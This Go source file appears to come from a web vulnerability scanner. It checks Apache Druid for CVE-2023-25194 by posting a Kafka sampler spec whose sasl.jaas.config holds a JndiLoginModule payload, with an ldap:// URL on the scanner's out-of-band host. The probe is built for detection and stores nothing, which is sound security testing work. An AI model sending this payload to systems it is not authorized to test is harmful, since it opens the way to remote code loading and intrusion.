package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"net/http"
	"net/url"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(DruidKafkaJNDI{}) }

const ruleDruidKafkaJNDI = "app.druid.cve-2023-25194"

// DruidKafkaJNDI checks Apache Druid for CVE-2023-25194 (kafka-clients
// before 3.4, Druid before 26.0.0): the indexer's sampler, open without
// credentials by default, builds a Kafka consumer from the properties it is
// sent, and kafka-clients runs the JAAS login module sasl.jaas.config
// names, JndiLoginModule included, which looks up its provider URL over
// JNDI: an LDAP server of anyone's choosing answers, and older Java runs
// what it sends.
//
// With --oob only: on Druid (its /status, below 26.0.0), it asks the
// sampler for a Kafka source whose sasl.jaas.config is JndiLoginModule
// with an ldap:// URL on the out-of-band host, and reports the lookup.
// The Kafka broker is 127.0.0.1:1 (nothing), the out-of-band server
// answers nothing a JNDI client loads, and the sampler stores nothing.
// Validated on 25.0.0 and 26.0.0 in test/labs/druid-kafka.
type DruidKafkaJNDI struct{}

func (DruidKafkaJNDI) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.druid-kafka-jndi",
		Name: "Apache Druid Kafka JndiLoginModule lookup (CVE-2023-25194)",
		Description: "With --oob, on Apache Druid, samples a Kafka source whose sasl.jaas.config is JndiLoginModule with " +
			"an LDAP URL on the out-of-band host: the lookup means anyone makes Druid load JNDI objects. Nothing is stored.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "druid", "java", "jndi", "oob"},
		Rules:         []string{ruleDruidKafkaJNDI},
	}
}

func (DruidKafkaJNDI) Run(ctx context.Context, env *engine.Env) error {
	if env.Settings.OOB == nil {
		return nil
	}
	base := druidBase(env)
	if base == nil {
		return nil
	}
	st, err := env.HTTP.Get(ctx, base.ResolveReference(&url.URL{Path: "status"}).String())
	if err != nil || st.Response.StatusCode != http.StatusOK {
		return nil
	}
	var s struct {
		Version string `json:"version"`
	}
	if json.Unmarshal(st.Body, &s) != nil || s.Version == "" {
		return nil
	}
	fixed, _ := versions.ParseVersion("26.0.0")
	if v, ok := versions.ParseVersion(s.Version); ok && versions.Compare(v, fixed) >= 0 {
		return nil
	}
	sampler := base.ResolveReference(&url.URL{Path: "druid/indexer/v1/sampler", RawQuery: "for=connect"}).String()
	loc := finding.Location{URL: sampler, Method: http.MethodPost, Parameter: "sasl.jaas.config", ParameterIn: "body"}
	sent := &inject.OOBProbe{}
	var payload string
	host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
		return finding.Finding{RuleID: ruleDruidKafkaJNDI, Confidence: finding.ConfidenceCertain, Location: loc,
			Evidence: inject.OOBEvidence(sent, payload, is, map[string]string{"version": s.Version,
				"lookup": "kafka-clients ran JndiLoginModule from the sampler's consumer properties and looked up the LDAP URL"})}, true
	})
	if !ok {
		return nil
	}
	payload = `com.sun.security.auth.module.JndiLoginModule required user.provider.url="ldap://` + host +
		`/yawast" useFirstPass="true" serviceName="x" group.provider.url="x";`
	spec := map[string]any{
		"type": "kafka",
		"spec": map[string]any{
			"type": "kafka",
			"ioConfig": map[string]any{
				"type": "kafka",
				"consumerProperties": map[string]any{
					"bootstrap.servers": "127.0.0.1:1",
					"sasl.mechanism":    "SCRAM-SHA-256",
					"security.protocol": "SASL_SSL",
					"sasl.jaas.config":  payload,
				},
				"topic":             "yawast",
				"useEarliestOffset": true,
				"inputFormat":       map[string]any{"type": "regex", "pattern": "(.*)", "columns": []string{"raw"}},
			},
			"dataSchema": map[string]any{
				"dataSource":      "yawast",
				"timestampSpec":   map[string]any{"column": "!!!_no_such_column_!!!", "missingValue": "2020-01-01T00:00:00Z"},
				"dimensionsSpec":  map[string]any{},
				"granularitySpec": map[string]any{"rollup": false},
			},
			"tuningConfig": map[string]any{"type": "kafka"},
		},
		"samplerConfig": map[string]any{"numRows": 1, "timeoutMs": 5000},
	}
	body, _ := json.Marshal(spec)
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, sampler, bytes.NewReader(body))
	if err != nil {
		return nil
	}
	req.Header.Set("Content-Type", "application/json")
	if ex, err := env.HTTP.Do(req); err == nil {
		sent.Sent(ex)
	}
	return nil
}
